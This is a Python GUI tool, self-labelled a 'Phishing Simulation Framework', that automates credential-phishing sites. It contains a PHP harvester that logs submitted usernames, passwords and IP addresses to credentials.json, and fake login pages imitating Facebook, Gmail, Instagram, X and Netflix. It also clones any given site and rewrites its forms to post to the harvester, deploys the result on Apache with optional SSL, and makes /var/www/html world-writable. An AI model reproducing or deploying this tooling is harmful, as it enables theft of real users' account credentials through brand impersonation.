import os
import subprocess
import shutil
import json
import re
import tkinter as tk
from tkinter import ttk, messagebox

# =================================================================
# 1. PHP HARVESTER BASE 
# =================================================================
PHP_BASE_CODE = """<?php
header('Content-Type: text/html');
header("Access-Control-Allow-Origin: *");

$file = 'credentials.json';
$data = $_POST; 

if (!empty($data)) {
    $data['time'] = date('Y-m-d H:i:s');
    $data['ip'] = $_SERVER['REMOTE_ADDR'];

    $current_data = file_exists($file) ? json_decode(file_get_contents($file), true) : [];
    if (!is_array($current_data)) $current_data = [];

    $current_data[] = $data;
    file_put_contents($file, json_encode($current_data, JSON_PRETTY_PRINT));
}

// נשארים ב-localhost בצורה חלקה
echo "<script>window.location.href='index.html';</script>";
?>"""

# --- 2. HTML Templates ---

# --- 2. HTML Templates ---

# Facebook
FB_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Facebook - Log In or Sign Up</title>
    <style>
        body { background-color: #f0f2f5; font-family: sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }
        .container { display: flex; width: 800px; justify-content: space-around; }
        .login-box { background: white; width: 350px; padding: 20px; border-radius: 10px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); text-align: center; }
        input { width: 90%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 6px; }
        button { width: 95%; padding: 10px; background: #1877f2; color: white; border: none; border-radius: 6px; font-weight: bold; cursor: pointer; }
        button:hover { background-color: #166fe5; }
        h1 { color: #1877f2; font-size: 50px; }
    </style>
</head>
<body>
    <div class="container">
        <div>
            <h1>facebook</h1>
            <p style="font-size: 24px;">Connect with friends and the world around you on Facebook.</p>
        </div>
        <div class="login-box">
            <form action="post.php" method="POST">
                <input type="text" name="email" placeholder="Email or Phone Number" required>
                <input type="password" name="pass" placeholder="Password" required>
                <button type="submit">Log In</button>
            </form>
        </div>
    </div>
</body>
</html>
"""

# Gmail
GMAIL_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Sign in - Google Accounts</title>
    <style>
        body { font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; background-color: #fff; margin: 0; }
        .login-container { width: 450px; padding: 48px 40px 36px; border: 1px solid #dadce0; border-radius: 8px; text-align: center; }
        .logo { color: #4285F4; font-size: 24px; font-weight: bold; margin-bottom: 10px; display: inline-block; }
        input { width: 100%; padding: 13px 15px; margin-bottom: 20px; border: 1px solid #dadce0; border-radius: 4px; box-sizing: border-box; }
        button { background-color: #1a73e8; color: white; border: none; padding: 10px 24px; border-radius: 4px; font-weight: bold; cursor: pointer; float: right; }
    </style>
</head>
<body>
    <div class="login-container">
        <span class="logo"><span style="color:#4285F4">G</span><span style="color:#EA4335">o</span><span style="color:#FBBC05">o</span><span style="color:#4285F4">g</span><span style="color:#34A853">l</span><span style="color:#EA4335">e</span></span>
        <h1>Sign in</h1>
        <p>Use your Google Account</p>
        <form action="post.php" method="POST">
            <input type="email" name="email" placeholder="Email or phone" required>
            <input type="password" name="pass" placeholder="Enter your password" required>
            <div style="overflow: hidden; margin-top: 20px;">
                <button type="submit">Next</button>
            </div>
        </form>
    </div>
</body>
</html>
"""

# Instagram
INSTAGRAM_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Instagram</title>
    <style>
        body { background-color: #fafafa; font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-box { background: white; width: 350px; padding: 40px; border: 1px solid #dbdbdb; text-align: center; }
        h1 { font-family: 'Billabong', sans-serif; font-size: 40px; margin-bottom: 30px; }
        input { width: 100%; padding: 10px; margin-bottom: 10px; border: 1px solid #dbdbdb; border-radius: 3px; background: #fafafa; box-sizing: border-box; }
        button { width: 100%; padding: 8px; background-color: #0095f6; color: white; border: none; border-radius: 4px; font-weight: bold; cursor: pointer; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="login-box">
        <h1>Instagram</h1>
        <form action="post.php" method="POST">
            <input type="text" name="username" placeholder="Phone number, username, or email" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Log In</button>
        </form>
    </div>
</body>
</html>
"""

# Twitter / X
TWITTER_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Sign in to X</title>
    <style>
        body { background-color: black; color: white; font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-box { width: 300px; text-align: center; }
        h1 { font-size: 30px; margin-bottom: 30px; }
        input { width: 100%; padding: 15px; margin-bottom: 15px; border: 1px solid #333; border-radius: 4px; background: black; color: white; box-sizing: border-box; }
        button { width: 100%; padding: 10px; background-color: white; color: black; border: none; border-radius: 20px; font-weight: bold; cursor: pointer; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="login-box">
        <h1>Sign in to X</h1>
        <form action="post.php" method="POST">
            <input type="text" name="username" placeholder="Phone, email, or username" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Next</button>
        </form>
    </div>
</body>
</html>
"""

# Netflix (NEW!)
NETFLIX_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Netflix</title>
    <style>
        body { background-image: url('https://assets.nflxext.com/ffe/siteui/vlv3/dace47b4-a5cb-4368-80fe-c26f3e77d540/f5b52435-458f-498f-9d1d-ccd4f1af9913/IL-en-20231023-popsignuptwoweeks-perspective_alpha_website_large.jpg'); background-size: cover; font-family: 'Helvetica Neue',Helvetica,Arial,sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .overlay { background-color: rgba(0,0,0,0.5); width: 100%; height: 100%; position: absolute; }
        .login-box { background-color: rgba(0,0,0,0.75); width: 450px; padding: 60px; border-radius: 4px; position: relative; z-index: 1; color: white; box-sizing: border-box; }
        h1 { margin-bottom: 28px; font-size: 32px; font-weight: 500; }
        input { width: 100%; padding: 16px 20px; margin-bottom: 16px; border: none; border-radius: 4px; background: #333; color: white; font-size: 16px; box-sizing: border-box; }
        input::placeholder { color: #8c8c8c; }
        button { width: 100%; padding: 16px; background-color: #e50914; color: white; border: none; border-radius: 4px; font-size: 16px; font-weight: 700; cursor: pointer; margin-top: 24px; }
        button:hover { background-color: #c11119; }
        .help { color: #b3b3b3; font-size: 13px; margin-top: 10px; display: flex; justify-content: space-between; }
    </style>
</head>
<body>
    <div class="overlay"></div>
    <div class="login-box">
        <h1>Sign In</h1>
        <form action="post.php" method="POST">
            <input type="text" name="email" placeholder="Email or phone number" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Sign In</button>
            <div class="help">
                <span>Remember me</span>
                <span>Need help?</span>
            </div>
        </form>
    </div>
</body>
</html>
"""


# =================================================================
# 3. MAIN APPLICATION CLASS 
# =================================================================
class PhishingApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Phishing Automation Tool")
        self.root.geometry("800x600")
        self.working_dir = "/var/www/html/phishing_site"
        self.create_widgets()

    def create_widgets(self):
        # Header
        tk.Label(self.root, text="XE107 - Phishing Simulation Framework", font=("Arial", 14, "bold")).pack(pady=10)

        # 1. Dependency Management
        frame1 = ttk.LabelFrame(self.root, text="1. Dependency Management")
        frame1.pack(fill="x", padx=10, pady=5)
        ttk.Button(frame1, text="Check & Install Tools", command=self.install_dependencies).pack(pady=5)

        # 2. Setup Template / Clone
        frame2 = ttk.LabelFrame(self.root, text="2. Setup Template / Clone")
        frame2.pack(fill="x", padx=10, pady=5)
        
        self.mode = tk.StringVar(value="Clone")
        
        row1 = tk.Frame(frame2)
        row1.pack(fill="x", padx=5, pady=2)
        ttk.Radiobutton(row1, text="Clone Website (URL):", variable=self.mode, value="Clone").pack(side="left")
        self.url_entry = ttk.Entry(row1, width=50)
        self.url_entry.pack(side="left", padx=5)
        self.url_entry.insert(0, "https://cfc.cyberiumarena.com/login/")
        
        row2 = tk.Frame(frame2)
        row2.pack(fill="x", padx=5, pady=2)
        ttk.Radiobutton(row2, text="Built-in Template:", variable=self.mode, value="Template").pack(side="left")
        self.template_box = ttk.Combobox(row2, values=["Facebook", "Gmail", "Instagram", "Twitter", "Netflix"], state="readonly")
        self.template_box.pack(side="left", padx=5)
        self.template_box.current(0)

        # 3. Domain & SSL Setup
        frame3 = ttk.LabelFrame(self.root, text="3. Domain & SSL Setup")
        frame3.pack(fill="x", padx=10, pady=5)
        self.use_ssl = tk.BooleanVar(value=False)
        ttk.Checkbutton(frame3, text="Configure SSL (Only for owned domains)", variable=self.use_ssl).pack(side="left", padx=5)
        self.domain_entry = ttk.Entry(frame3, width=30)
        self.domain_entry.pack(side="left", padx=5)
        self.domain_entry.insert(0, "localhost")

        # Run Button
        ttk.Button(self.root, text="RUN FULL AUTOMATION", command=self.run_project).pack(pady=15)

        # Log Area
        self.log_area = tk.Text(self.root, height=12, bg="#1e1e1e", fg="#00ff00", font=("Consolas", 10))
        self.log_area.pack(fill="both", expand=True, padx=10, pady=5)

    def log(self, text):
        self.log_area.insert(tk.END, f"[*] {text}\n")
        self.log_area.see(tk.END)
        self.root.update()

    def install_dependencies(self):
        tools = ["wget", "apache2", "php", "libapache2-mod-php"]
        self.log("Checking dependencies...")
        for tool in tools:
            subprocess.run(["sudo", "apt-get", "install", "-y", tool], capture_output=True)
        self.log("Dependencies ready.")

    def setup_directory(self):
        creds_path = os.path.join(self.working_dir, "credentials.json")
        backup_content = ""
        
       
        if os.path.exists(creds_path):
            with open(creds_path, "r", encoding="utf-8") as f:
                backup_content = f.read()
                
       
        if os.path.exists(self.working_dir):
            shutil.rmtree(self.working_dir)
        os.makedirs(self.working_dir)
        
        
        if backup_content.strip():
            with open(creds_path, "w", encoding="utf-8") as f:
                f.write(backup_content)
        else:
            with open(creds_path, "w", encoding="utf-8") as f:
                f.write("[]")
                
       
        subprocess.run(["sudo", "chmod", "-R", "777", "/var/www/html"])
        subprocess.run(["sudo", "chown", "-R", "www-data:www-data", self.working_dir])

    def clone_site(self, url):
        self.setup_directory()
        self.log(f"Cloning {url}...")
        user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
        
       
        subprocess.run([
            "wget", "-E", "-H", "-k", "-K", "-p", "-nH",
            "--directory-prefix", self.working_dir,
            "-U", user_agent, "--no-check-certificate", url
        ], capture_output=True)

        expected_file = os.path.join(self.working_dir, "index.html")
        found = False
        
        if os.path.exists(expected_file):
            found = True
        else:
            for root, dirs, files in os.walk(self.working_dir):
                for file in files:
                    if file.endswith(".html"):
                        os.rename(os.path.join(root, file), expected_file)
                        found = True
                        break
                if found: break

        if not found:
            self.log("ERROR: Cloning failed. Using Template instead.")
            return

        self.inject_harvester(url)

    def create_template(self):
        self.setup_directory()
        selected_template = self.template_box.get()
        self.log(f"Creating {selected_template} Template...")

        content = ""
        redirect_url = "https://www.google.com"

        if selected_template == "Facebook":
            content = FB_TEMPLATE
            redirect_url = "https://www.facebook.com"
        elif selected_template == "Gmail":
            content = GMAIL_TEMPLATE
            redirect_url = "https://accounts.google.com"
        elif selected_template == "Instagram":
            content = INSTAGRAM_TEMPLATE
            redirect_url = "https://www.instagram.com"
        elif selected_template == "Twitter":
            content = TWITTER_TEMPLATE
            redirect_url = "https://twitter.com"
        elif selected_template == "Netflix":
            content = NETFLIX_TEMPLATE
            redirect_url = "https://www.netflix.com"

        with open(os.path.join(self.working_dir, "index.html"), "w") as f:
            f.write(content)

        self.inject_harvester(redirect_url)
        self.log(f"Template created! Redirect set to: {redirect_url}")

    def inject_harvester(self, original_url="https://www.google.com"):
        php_code = PHP_BASE_CODE
        
        with open(os.path.join(self.working_dir, "post.php"), "w") as f:
            f.write(php_code)
            
        import re
        for root, dirs, files in os.walk(self.working_dir):
            for file in files:
                if file.endswith(".html"):
                    filepath = os.path.join(root, file)
                    with open(filepath, 'r', errors='ignore') as f:
                        content = f.read()
                    
                   
                    content = re.sub(r'method="get"', 'method="post"', content, flags=re.IGNORECASE)
                    
                   
                    if 'action=' in content.lower():
                        content = re.sub(r'action="[^"]*"', 'action="post.php"', content, flags=re.IGNORECASE)
                    else:
                        content = content.replace('<form', '<form action="post.php"')
                        
                    with open(filepath, 'w', encoding="utf-8") as f:
                        f.write(content)

    def configure_apache(self, domain):
        self.log("Configuring Apache...")
        conf_content = f"""
<VirtualHost *:80>
    ServerName {domain}
    DocumentRoot {self.working_dir}
    <Directory {self.working_dir}>
        AllowOverride All
        Require all granted
    </Directory>
</VirtualHost>"""
        
        with open("phishing.conf", "w") as f:
            f.write(conf_content)
            
        subprocess.run(["sudo", "mv", "phishing.conf", "/etc/apache2/sites-available/phishing.conf"])
        subprocess.run(["sudo", "a2ensite", "phishing.conf"], capture_output=True)
        subprocess.run(["sudo", "systemctl", "restart", "apache2"], capture_output=True)

    def get_short_url(self, target_url):
        try:
            import requests
            return requests.get(f"http://tinyurl.com/api-create.php?url={target_url}").text
        except:
            return target_url

    def run_project(self):
        try:
            domain = self.domain_entry.get()
            
            if self.mode.get() == "Clone":
                if not self.url_entry.get():
                    messagebox.showerror("Error", "Enter URL")
                    return
                self.clone_site(self.url_entry.get())
            else:
                self.create_template()

            self.configure_apache(domain)

            if self.use_ssl.get():
                self.log("Running Certbot...")
                subprocess.run(["sudo", "certbot", "--apache", "-d", domain, "--non-interactive", "--agree-tos", "--register-unsafely-without-email"], capture_output=True)

            local_link = f"http://{domain}/index.html"
            short_link = self.get_short_url(local_link)

            self.log("--- SUCCESS ---")
            self.log(f"Local Access: {local_link}")
            
            messagebox.showinfo("Done", f"Site Ready!\nCheck browser: {local_link}")
            
        except Exception as e:
            self.log(f"ERROR: {str(e)}")

if __name__ == "__main__":
    root = tk.Tk()
    app = PhishingApp(root)
    root.mainloop()
